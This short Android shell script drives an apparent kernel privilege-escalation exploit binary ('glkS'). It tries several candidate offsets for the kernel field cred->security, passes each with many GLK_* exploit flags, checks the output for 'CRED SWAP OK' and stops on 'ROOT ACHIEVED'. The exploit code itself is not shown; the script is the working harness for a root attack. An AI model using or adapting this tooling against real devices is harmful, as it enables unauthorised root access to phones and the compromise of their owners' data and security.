#!/system/bin/sh
# Scan candidate offsets for cred->security; report the witness uid for each.
for off in 50 58 60 68 70 78; do
  out=$(GLK_WITNESS_REPORT=1 GLK_CRED_FAKE=$off GLK_CLEAN=1 GLK_OWNER_ZERO=1 \
        GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 \
        GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 GLK_DRIVE=1 GLK_ARM_CHILD=1 \
        GLK_PARENT_PAGE_OFF=1080 GLK_TARGET_TASK_CRED=1 \
        timeout 45 ./glkS --load-prebuilt-profile ./profile.bin 2>&1)
  uid=$(echo "$out" | grep -o 'witness uid=[0-9]*' | head -1)
  ok=$(echo "$out" | grep -c 'CRED SWAP OK')
  echo "sec=0x$off -> ${uid:-<no report>} swap_ok=$ok"
  if [ "$ok" -gt 0 ]; then
    echo "ROOT ACHIEVED with sec=0x$off"
    break
  fi
done
